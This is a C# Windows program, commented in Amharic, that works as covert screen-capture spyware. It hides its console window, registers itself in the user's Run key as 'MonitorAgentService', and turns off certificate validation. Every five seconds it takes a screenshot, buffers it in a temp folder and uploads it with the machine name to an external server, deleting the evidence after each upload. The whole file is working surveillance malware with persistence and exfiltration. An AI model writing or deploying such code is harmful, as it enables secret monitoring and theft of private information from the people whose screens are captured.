using System;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Http;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;
using Microsoft.Win32;

namespace ConsoleApp1
{
    internal class Program
    {
        private static string localFolder = @"C:\Windows\Temp\DskLogs";
        private static string serverUrl = "https://monitor-server-bay.vercel.app/";

        static async Task Main(string[] args)
        {
            // 💡 ማሻሻያ 1፦ የሬንደርን የደህንነት (HTTPS) መስመር በሀይል ለመስበር TLS 1.2 ን መፍቀድ
            ServicePointManager.Expect100Continue = true;
            ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12 | SecurityProtocolType.Tls11 | SecurityProtocolType.Tls;
            ServicePointManager.ServerCertificateValidationCallback += (sender, cert, chain, sslPolicyErrors) => true;

            AddToStartup();

            if (!Directory.Exists(localFolder))
            {
                Directory.CreateDirectory(localFolder);
            }

            HideConsoleWindow();

            while (true)
            {
                try
                {
                    string pcName = Environment.MachineName;
                    string timestamp = DateTime.Now.ToString("yyyyMMdd_HHmmss");
                    string filePath = Path.Combine(localFolder, $"{pcName}_{timestamp}.jpg");

                    CaptureDesktop(filePath);
                    CleanOldLocalFiles();

                    if (System.Net.NetworkInformation.NetworkInterface.GetIsNetworkAvailable() && File.Exists(filePath))
                    {
                        // ኔትወርክ ሲመጣ የቆዩትንም ጭምር መላክ
                        await SyncOfflineFiles(pcName);
                        await UploadFile(filePath, pcName);
                    }
                }
                catch { }

                Thread.Sleep(5000); // በየ 5 ሰከንዱ
            }
        }

        private static void CaptureDesktop(string filename)
        {
            try
            {
                Rectangle bounds = Screen.PrimaryScreen.Bounds;
                using (Bitmap bitmap = new Bitmap(bounds.Width, bounds.Height))
                {
                    using (Graphics g = Graphics.FromImage(bitmap))
                    {
                        g.CopyFromScreen(Point.Empty, Point.Empty, bounds.Size);
                    }
                    bitmap.Save(filename, ImageFormat.Jpeg);
                }
            }
            catch { }
        }

        // 💡 ማሻሻያ 2፦ የፊልድ ስሙን "file" አድርጎ በጥራት የሚልከው የ HttpClient አሠራር
        private static async Task UploadFile(string filePath, string pcName)
        {
            using (var client = new HttpClient())
            {
                client.DefaultRequestHeaders.Add("x-pc-name", pcName);
                client.Timeout = TimeSpan.FromMinutes(2); // የሬንደር ሰርቨር እስኪነቃ መታገሻ

                using (var content = new MultipartFormDataContent())
                {
                    try
                    {
                        using (var fileStream = new FileStream(filePath, FileMode.Open, FileAccess.Read))
                        {
                            var streamContent = new StreamContent(fileStream);

                            // 💡 በጣም ወሳኝ መስመር፦ የሬንደር ሰርቨሩ የሚፈልገውን "file" የሚለውን ስም እዚህ ጋር ያረጋግጣል
                            content.Add(streamContent, "file", Path.GetFileName(filePath));

                            var response = await client.PostAsync(serverUrl, content);
                            if (response.IsSuccessStatusCode)
                            {
                                fileStream.Close();
                                if (File.Exists(filePath)) { File.Delete(filePath); }
                            }
                        }
                    }
                    catch { }
                }
            }
        }

        private static async Task SyncOfflineFiles(string pcName)
        {
            if (!Directory.Exists(localFolder)) return;
            string[] files = Directory.GetFiles(localFolder, "*.jpg");
            foreach (string file in files)
            {
                if (File.Exists(file))
                {
                    await UploadFile(file, pcName);
                }
            }
        }

        private static void CleanOldLocalFiles()
        {
            try
            {
                if (!Directory.Exists(localFolder)) return;
                string[] files = Directory.GetFiles(localFolder, "*.jpg");
                foreach (string file in files)
                {
                    FileInfo fi = new FileInfo(file);
                    if (fi.CreationTime < DateTime.Now.AddDays(-1))
                    {
                        fi.Delete();
                    }
                }
            }
            catch { }
        }

        private static void AddToStartup()
        {
            try
            {
                string appName = "MonitorAgentService";
                string exePath = Application.ExecutablePath;
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true))
                {
                    key.SetValue(appName, "\"" + exePath + "\"");
                }
            }
            catch { }
        }

        private static void HideConsoleWindow()
        {
            try
            {
                IntPtr handle = GetConsoleWindow();
                if (handle != IntPtr.Zero)
                {
                    ShowWindow(handle, SW_HIDE);
                }
            }
            catch { }
        }

        [System.Runtime.InteropServices.DllImport("kernel32.dll")]
        private static extern IntPtr GetConsoleWindow();

        [System.Runtime.InteropServices.DllImport("user32.dll")]
        private static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        private const int SW_HIDE = 0;
    }
}
